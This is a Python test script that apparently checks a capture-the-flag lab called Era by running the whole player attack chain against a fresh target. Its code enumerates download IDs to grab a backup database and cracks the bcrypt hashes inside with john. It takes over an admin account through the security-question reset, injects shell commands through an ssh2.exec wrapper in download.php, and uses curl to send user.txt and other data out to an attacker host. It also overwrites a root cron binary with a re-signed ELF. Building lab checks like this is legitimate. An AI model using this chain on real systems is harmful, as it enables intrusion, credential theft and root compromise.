#!/usr/bin/env python3
"""External, fresh-instance Era player-chain test.

The attacker runs in a separate container. No docker exec, target filesystem
mount, pre-seeded session, known credential shortcut, or direct Flag read is
used. The only values compared with expected answers come from the immutable
release manifest in the repository.
"""
import ftplib
import http.cookiejar
import io
import ipaddress
import json
import os
import re
import socket
import subprocess
import threading
import time
import urllib.parse
import urllib.request
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer

TARGET = os.environ.get("ERA_TARGET_IP", "127.0.0.1")
ipaddress.ip_address(TARGET)
ATTACKER = "attacker"
PORT = 8088
MANIFEST = "/work/era-release.json"
WORDLIST = "/work/era-ci-wordlist.txt"
EXPECTED = json.load(open(MANIFEST))["flags"]
STAGE = os.environ.get("ERA_STAGE", "root")
if STAGE not in {"archive", "identity", "ftp", "user", "root", "integrated"}:
    raise SystemExit("ERA_STAGE must be archive, identity, ftp, user, root or integrated")
RESULTS = {}
SIGNATURE = b""
MONITOR = b""

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path.startswith("/root-proof?"):
            data = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            RESULTS["root_uid"] = data.get("uid", [""])[0]
            RESULTS["root_readable"] = data.get("readable", [""])[0]
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"OK")
        elif self.path == "/monitor" and MONITOR:
            self.send_response(200)
            self.send_header("Content-Length", str(len(MONITOR)))
            self.end_headers()
            self.wfile.write(MONITOR)
        else:
            self.send_error(404)

    def do_POST(self):
        global SIGNATURE
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        if self.path == "/signature":
            SIGNATURE = body
        elif self.path == "/result":
            data = urllib.parse.parse_qs(body.decode(errors="replace"))
            stage = data.get("stage", [""])[0]
            RESULTS[stage] = data.get("value", [""])[0]
        elif self.path == "/root-proof":
            data = urllib.parse.parse_qs(body.decode(errors="replace"))
            RESULTS["root_uid"] = data.get("uid", [""])[0]
            RESULTS["root_readable"] = data.get("readable", [""])[0]
            RESULTS["root_proof_flag"] = data.get("flag", [""])[0]
        else:
            self.send_error(404)
            return
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK")

    def log_message(self, *_):
        pass

def opener():
    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )

def request(client, host, path, values=None, query=None):
    url = "http://" + TARGET + path
    if query is not None:
        url += "?" + query
    data = urllib.parse.urlencode(values).encode() if values is not None else None
    req = urllib.request.Request(url, data=data, headers={"Host": host})
    return client.open(req, timeout=25)

def wait_result(key, timeout=25):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if key in RESULTS:
            return RESULTS[key]
        time.sleep(.2)
    raise RuntimeError("callback timed out: " + key)

def check(stage, value):
    actual = value.strip()
    if actual != EXPECTED[stage]:
        raise RuntimeError(stage + " Flag did not match immutable release manifest")
    print("PASS " + stage + ": exact Flag obtained through player path")

def preview(client, host, command, eric_password):
    # download.php appends its selected file path to the wrapper URI. A shell
    # command separator keeps that suffix from changing the intended command.
    uri = "ssh2.exec://eric:" + urllib.parse.quote(eric_password, safe="") + "@127.0.0.1/" + urllib.parse.quote(
        command + ";", safe="/:@"
    )
    query = "id=54&show=true&format=" + uri
    try:
        request(client, host, "/download.php", query=query).read()
    except Exception:
        # The SSH exec stream is intentionally blind; the out-of-band callback
        # is the assertion, not the HTTP response body.
        pass

def main():
    landing = urllib.request.urlopen("http://" + TARGET + "/", timeout=20).read().decode()
    link = re.search(r'href=["\']https?://([^/"\']+)', landing)
    if not link:
        raise RuntimeError("public landing page did not expose a portal URL")
    host = link.group(1)
    if host != "file.era.test":
        raise RuntimeError("unexpected portal Host discovered: " + host)
    print("PASS public IP:80 entry and portal hostname discovery")

    guest = opener()
    request(guest, host, "/register.php").read()
    request(guest, host, "/register.php", {
        "username": "era_player_ci", "password": "PlayerPass123"
    }).read()
    request(guest, host, "/login.php", {
        "username": "era_player_ci", "password": "PlayerPass123"
    }).read()
    print("PASS player registration and login")

    backup = None
    backup_id = None
    for file_id in range(1, 201):
        try:
            payload = request(guest, host, "/download.php",
                              query="id=" + str(file_id) + "&dl=true").read()
        except Exception:
            continue
        if payload.startswith(b"PK\x03\x04"):
            try:
                with zipfile.ZipFile(io.BytesIO(payload)) as z:
                    if "filedb.sqlite" in z.namelist():
                        backup, backup_id = payload, file_id
                        break
            except zipfile.BadZipFile:
                pass
    if backup is None:
        raise RuntimeError("download ID enumeration did not find the backup")
    with zipfile.ZipFile(io.BytesIO(backup)) as z:
        db_bytes = z.read("filedb.sqlite")
        archive_text = z.read("ops/archive-audit.txt").decode()
    archive_match = re.search(r"TTP\{[a-z2-7]{16}\}", archive_text)
    if not archive_match:
        raise RuntimeError("archive Flag not found in retrieved backup document")
    check("archive", archive_match.group(0))
    if STAGE == "archive":
        print("PASS Era Archive Challenge: Archive Flag retrieved from a fresh public-entry target")
        return
    open("/tmp/era-player.sqlite", "wb").write(db_bytes)
    print("PASS authenticated IDOR found backup ID " + str(backup_id))

    with open("/tmp/era-hashes.txt", "w") as f:
        import sqlite3
        db = sqlite3.connect("/tmp/era-player.sqlite")
        for name, digest in db.execute("SELECT user_name,user_password FROM users"):
            f.write(name + ":" + digest + "\n")
        db.close()
    subprocess.run(["john", "--format=bcrypt", "--wordlist=" + WORDLIST,
                    "/tmp/era-hashes.txt"],
                   check=True, timeout=90, stdout=subprocess.DEVNULL)
    shown = subprocess.check_output(["john", "--show", "--format=bcrypt",
                                     "/tmp/era-hashes.txt"],
                                    text=True)
    creds = {}
    for line in shown.splitlines():
        parts = line.split(":")
        if len(parts) >= 2:
            creds[parts[0]] = parts[1]
    if creds.get("yuri") != "mustang" or creds.get("eric") != "america":
        raise RuntimeError("offline bcrypt recovery did not recover the service credentials")
    print("PASS offline bcrypt cracking of credentials from the downloaded database")

    if STAGE != "identity":
        ftp = ftplib.FTP()
        ftp.connect(TARGET, 21, timeout=20)
        ftp.login("yuri", creds["yuri"])
        audit = io.BytesIO()
        ftp.retrbinary("RETR deployment/transfer-audit.txt", audit.write)
        module = io.BytesIO()
        ftp.retrbinary("RETR php8.2_conf/ssh2.so", module.write)
        ftp.quit()
        if b"Reference: " not in audit.getvalue() or not module.getvalue().startswith(b"\x7fELF"):
            raise RuntimeError("FTP deployment evidence or native SSH2 extension missing")
        ftp_match = re.search(rb"TTP\{[a-z2-7]{16}\}", audit.getvalue())
        if not ftp_match:
            raise RuntimeError("FTP audit document did not contain its Flag")
        check("ftp", ftp_match.group(0).decode())
        print("PASS recovered account authenticated to real FTP service")
        if STAGE == "ftp":
            print("PASS Era Credential Discovery Challenge: Archive + FTP Flags retrieved")
            return

    yuri = opener()
    request(yuri, host, "/login.php", {"username": "yuri", "password": creds["yuri"]}).read()
    request(yuri, host, "/reset.php", {
        "username": "admin_ef01cab31aa",
        "new_answer1": "ci-school", "new_answer2": "ci-pet", "new_answer3": "ci-city"
    }).read()
    admin = opener()
    request(admin, host, "/security_login.php", {
        "username": "admin_ef01cab31aa",
        "answer1": "ci-school", "answer2": "ci-pet", "answer3": "ci-city"
    }).read()
    admin_page = request(admin, host, "/manage.php").read().decode()
    identity = re.search(r"Review token:</p>.*?(TTP\{[a-z2-7]{16}\})", admin_page, re.S)
    if not identity:
        identity = re.search(r"TTP\{[a-z2-7]{16}\}", admin_page)
    if not identity:
        raise RuntimeError("administrator session did not expose the review token")
    check("identity", identity.group(1) if identity.lastindex else identity.group(0))
    if STAGE == "identity":
        print("PASS Era Identity Recovery Challenge: Archive + Identity Flags retrieved")
        return
    print("PASS compromised recovery flow established administrator session")

    server = HTTPServer(("0.0.0.0", PORT), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    preview(admin, host,
        "curl -fsS -X POST --data-urlencode stage=user "
        "--data-urlencode value=\"$(cat /home/eric/user.txt)\" "
        "http://" + ATTACKER + ":" + str(PORT) + "/result", creds["eric"])
    user_value = wait_result("user")
    check("user", user_value)
    if STAGE == "user":
        print("PASS Era Local Access Challenge: Archive + FTP + Identity + User Flags retrieved")
        server.shutdown()
        server.server_close()
        return
    print("PASS HTTP preview triggered native SSH2 command execution as eric")

    # Ask the target to return the original signature section through the same
    # blind command channel, then attach it to a CI-only proof ELF. The real
    # root cron runs it; it writes the Root Flag into the existing group-readable
    # status log, which the player retrieves through the same eric SSH2 channel.
    preview(admin, host,
        "objcopy --dump-section .text_sig=/tmp/era-player.sig "
        "/opt/AV/periodic-checks/monitor && "
        "curl -fsS --data-binary @/tmp/era-player.sig "
        "http://" + ATTACKER + ":" + str(PORT) + "/signature", creds["eric"])
    deadline = time.time() + 20
    while time.time() < deadline and not SIGNATURE:
        time.sleep(.2)
    if not SIGNATURE:
        raise RuntimeError("could not retrieve original signer identity section")
    open("/tmp/era-player.sig", "wb").write(SIGNATURE)
    subprocess.run(["objcopy", "--add-section", ".text_sig=/tmp/era-player.sig",
                    "/work/monitor-proof", "/tmp/monitor-player"], check=True)
    global MONITOR
    MONITOR = open("/tmp/monitor-player", "rb").read()

    preview(admin, host,
        "curl -fsS http://" + ATTACKER + ":" + str(PORT) +
        "/monitor -o /tmp/era-player-monitor && "
        "cat /tmp/era-player-monitor > /opt/AV/periodic-checks/monitor", creds["eric"])
    print("PASS recovered administrator session triggered signed-monitor replacement")

    proof_flag = wait_result("root_proof_flag", timeout=150)
    if RESULTS.get("root_uid") != "0" or RESULTS.get("root_readable") != "1":
        raise RuntimeError("root cron proof did not confirm UID 0 and readable root.txt")
    check("root", proof_flag)
    preview(admin, host,
        "curl -fsS -X POST --data-urlencode stage=root "
        "--data-urlencode value=\"$(grep 'PLAYER_ROOT_PROOF:' /opt/AV/periodic-checks/status.log | "
        "tail -n 1 | sed 's/.*flag=//')\" "
        "http://" + ATTACKER + ":" + str(PORT) + "/result", creds["eric"])
    root_flag = wait_result("root", timeout=25)
    check("root", root_flag)
    print("PASS root cron payload exposed the exact Root Flag through the eric SSH2 player channel")
    print("PASS Era complete fresh-instance player chain retrieved all five Flags")
    server.shutdown()
    server.server_close()

if __name__ == "__main__":
    main()
